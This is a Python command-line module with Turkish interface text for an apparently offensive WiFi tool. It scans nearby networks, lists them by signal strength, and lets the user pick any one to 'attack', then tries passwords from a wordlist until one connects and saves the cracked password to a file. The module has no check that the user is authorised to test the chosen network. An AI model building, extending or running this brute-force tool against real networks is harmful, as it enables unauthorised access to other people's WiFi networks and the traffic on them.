import time
from pathlib import Path
from typing import Optional
import typer
from rich.table import Table
from rich.panel import Panel

from utils import load_wordlist, format_duration, console
from wifi import scan_wifi, wifi_brute_force, WifiNetwork
from ui.views import DIM, NEON_GREEN, NEON_CYAN, NEON_MAGENTA, NEON_YELLOW, NEON_RED, _signal_bar


def wifi_tara(
    refresh: int = typer.Option(3, "-r", "--refresh", help="Tarama yenileme araligi (saniye)"),
    count: int = typer.Option(0, "-c", "--count", help="Kac defa taransin (0 = sonsuz)"),
):
    console.print("\n[bold bright_magenta]WiFi Ag Taramasi Baslatiliyor...[/]")
    console.print(f"[dim]Yenileme: {refresh}s | Tekrar: {'sonsuz' if count == 0 else count}[/]\n")
    scan_count = 0
    try:
        while count == 0 or scan_count < count:
            scan_count += 1
            try:
                networks = scan_wifi()
            except RuntimeError as e:
                console.print(f"[bright_red]Hata: {e}[/]")
                break
            if not networks:
                console.print(f"[yellow]WiFi agi bulunamadi. [{scan_count}] Tekrar deneniyor...[/]")
                time.sleep(refresh)
                continue
            networks.sort(key=lambda n: n.signal, reverse=True)
            table = Table(border_style=DIM, header_style="bold bright_magenta", show_header=True)
            table.add_column("#", style=DIM, width=4)
            table.add_column("SSID", style=NEON_GREEN, width=24)
            table.add_column("BSSID", style=NEON_CYAN, width=18)
            table.add_column("Sinyal", style=NEON_YELLOW, width=8)
            table.add_column("Kanal", style=DIM, width=6)
            table.add_column("Guvenlik", style=NEON_RED, width=16)
            for i, nw in enumerate(networks, 1):
                table.add_row(str(i), nw.ssid[:23] if len(nw.ssid) > 23 else nw.ssid, nw.bssid,
                              f"{_signal_bar(nw.signal)} {nw.signal}%", str(nw.channel) if nw.channel else "-",
                              nw.security[:15] if len(nw.security) > 15 else nw.security)
            console.clear()
            console.print(f"\n[bold bright_magenta]WiFi Aglari [/][bold bright_green]({len(networks)} ag, tarama #{scan_count})[/]")
            console.print(table)
            console.print(f"\n[dim]wifi-saldir komutu ile bu aglara brute force yapabilirsiniz[/]")
            if count == 0 or scan_count < count:
                time.sleep(refresh)
    except KeyboardInterrupt:
        console.print("\n[yellow]Tarama durduruldu.[/]")
        raise typer.Exit()


def wifi_saldir(
    ssid: str = typer.Argument(..., help="Hedef WiFi SSID"),
    passlist: Optional[Path] = typer.Option(None, "-P", "--passlist", help="Parola wordlist dosyasi"),
    password: Optional[str] = typer.Option(None, "-w", "--password", help="Tekil parola (test icin)"),
    bssid: Optional[str] = typer.Option(None, "-b", "--bssid", help="Hedef BSSID (MAC adresi)"),
    timeout: float = typer.Option(12.0, "--timeout", help="Baglanti denemesi timeout (saniye)"),
    output: Optional[Path] = typer.Option(None, "-o", "--output", help="Bulunan parola icin cikti dosyasi"),
):
    if password:
        credentials = [(password,)]
    elif passlist:
        pwds = load_wordlist(str(passlist))
        credentials = [(p,) for p in pwds]
    else:
        console.print("[bright_red]Parola belirtin: -w veya -P[/]")
        raise typer.Exit(code=1)

    target_bssid = bssid or ""
    console.print(f"\n[bold bright_magenta]WiFi Brute Force Baslatiliyor[/]")
    console.print(f"  [cyan]SSID:[/] [bright_green]{ssid}[/]  [cyan]BSSID:[/] [bright_green]{target_bssid or '(taranacak)'}[/]")
    console.print(f"  [cyan]Deneme sayisi:[/] [bright_green]{len(credentials)}[/]  [cyan]Timeout:[/] [bright_green]{timeout}s[/]\n")

    found = None
    total = len(credentials)
    start_time = time.monotonic()
    try:
        for idx, (pwd,) in enumerate(credentials, 1):
            elapsed = time.monotonic() - start_time
            rate = idx / elapsed if elapsed > 0 else 0
            pct = (idx / total) * 100
            bar_w = 40
            filled = int(bar_w * idx / total)
            bar = f"[bright_green]{'=' * filled}[/][bright_black]{'-' * (bar_w - filled)}[/]"
            console.print(f"\r  {bar} [neon.green]{pct:.1f}%[/]  [neon.cyan]{idx}/{total}[/]  [dim]{rate:.1f}/s[/]  [yellow]{pwd}[/]" + " " * 20, end="")
            success, msg = wifi_brute_force(ssid, pwd, target_bssid, timeout)
            if success:
                console.print(f"\n\n[bold bright_green][+] PAROLA BULUNDU: {pwd}[/]")
                console.print(f"[bright_green]   {msg}[/]")
                found = pwd
                break
    except KeyboardInterrupt:
        console.print("\n[yellow]Saldiri durduruldu.[/]")
        raise typer.Exit()
    console.print(f"\n[dim white]Toplam: {idx} deneme | Sure: {format_duration(time.monotonic() - start_time)}[/]")
    if found and output:
        from utils import save_results
        results_dicts = [{"protocol": "wifi", "host": target_bssid or ssid, "port": 0, "username": ssid,
                          "password": found, "success": True, "error": "", "elapsed": time.monotonic() - start_time}]
        saved_path = save_results(results_dicts, str(output), "json")
        console.print(f"[bold bright_green][+] Sonuc kaydedildi: {saved_path}[/]")
    if not found:
        console.print("[bright_red]Parola bulunamadi.[/]")


def wifi_menu(
    count: int = typer.Option(1, "-c", "--count", help="Kac defa taransin"),
):
    try:
        networks = scan_wifi()
    except RuntimeError as e:
        console.print(f"[bright_red]Hata: {e}[/]")
        raise typer.Exit(code=1)
    if not networks:
        console.print("[yellow]WiFi agi bulunamadi.[/]")
        raise typer.Exit()
    networks.sort(key=lambda n: n.signal, reverse=True)
    unique = {}
    for nw in networks:
        if nw.ssid not in unique or nw.signal > unique[nw.ssid].signal:
            unique[nw.ssid] = nw
    networks = list(unique.values())[:30]
    console.print(f"\n[bold bright_magenta]WiFi Aglari ({len(networks)} essiz)[/]\n")
    table = Table(border_style=DIM, header_style="bold bright_magenta")
    table.add_column("#", style=DIM, width=4)
    table.add_column("SSID", style=NEON_GREEN, width=28)
    table.add_column("Sinyal", style=NEON_YELLOW, width=8)
    table.add_column("Kanal", style=DIM, width=6)
    table.add_column("Guvenlik", style=NEON_RED, width=16)
    for i, nw in enumerate(networks, 1):
        table.add_row(str(i), nw.ssid[:27], f"{_signal_bar(nw.signal)} {nw.signal}%",
                      str(nw.channel) if nw.channel else "-", nw.security[:15])
    console.print(table)
    try:
        choice = typer.prompt(f"\n[bold bright_cyan]Saldirilacak agin numarasi (0 = cikis)[/]", default=0, type=int)
    except (KeyboardInterrupt, typer.Abort):
        console.print("\n[yellow]Cikis yapildi.[/]")
        return
    if choice < 1 or choice > len(networks):
        console.print(f"[bright_red][!] Gecerli bir ag numarasi secilmedi (1-{len(networks)} arasi olmali), cikiliyor.[/]")
        return
    selected = networks[choice - 1]
    console.print(f"\n[bold bright_green]Secilen: {selected.ssid}[/] [dim]({selected.bssid}, ch{selected.channel}, {selected.security})[/]")
    passlist_path = typer.prompt("[bold bright_cyan]Wordlist dosya yolu[/]", default="", type=str)
    if not passlist_path:
        console.print("[yellow]Wordlist belirtilmedi, cikiliyor.[/]")
        return
    timeout_val = typer.prompt("[bold bright_cyan]Timeout (saniye)[/]", default=12.0, type=float)
    console.print(f"\n[bold bright_magenta]Brute Force Baslatiliyor...[/]\n")
    try:
        pwds = load_wordlist(passlist_path)
    except FileNotFoundError as e:
        console.print(f"[bright_red]{e}[/]")
        return
    total = len(pwds)
    start_time = time.monotonic()
    found = None
    try:
        for idx, pwd in enumerate(pwds, 1):
            elapsed = time.monotonic() - start_time
            rate = idx / elapsed if elapsed > 0 else 0
            pct = (idx / total) * 100
            bar_w = 40
            filled = int(bar_w * idx / total)
            bar = f"[bright_green]{'=' * filled}[/][bright_black]{'-' * (bar_w - filled)}[/]"
            console.print(f"\r  {bar} [neon.green]{pct:.1f}%[/]  [neon.cyan]{idx}/{total}[/]  [dim]{rate:.1f}/s[/]  [yellow]{pwd}[/]" + " " * 20, end="")
            success, msg = wifi_brute_force(selected.ssid, pwd, selected.bssid, timeout_val)
            if success:
                console.print(f"\n\n[bold bright_green][+] PAROLA BULUNDU: {pwd}[/]")
                found = pwd
                break
    except KeyboardInterrupt:
        console.print("\n[yellow]Durduruldu.[/]")
    console.print(f"\n[dim white]Toplam: {idx} deneme | Sure: {format_duration(time.monotonic() - start_time)}[/]")
    if not found:
        console.print("[bright_red]Parola bulunamadi.[/]")
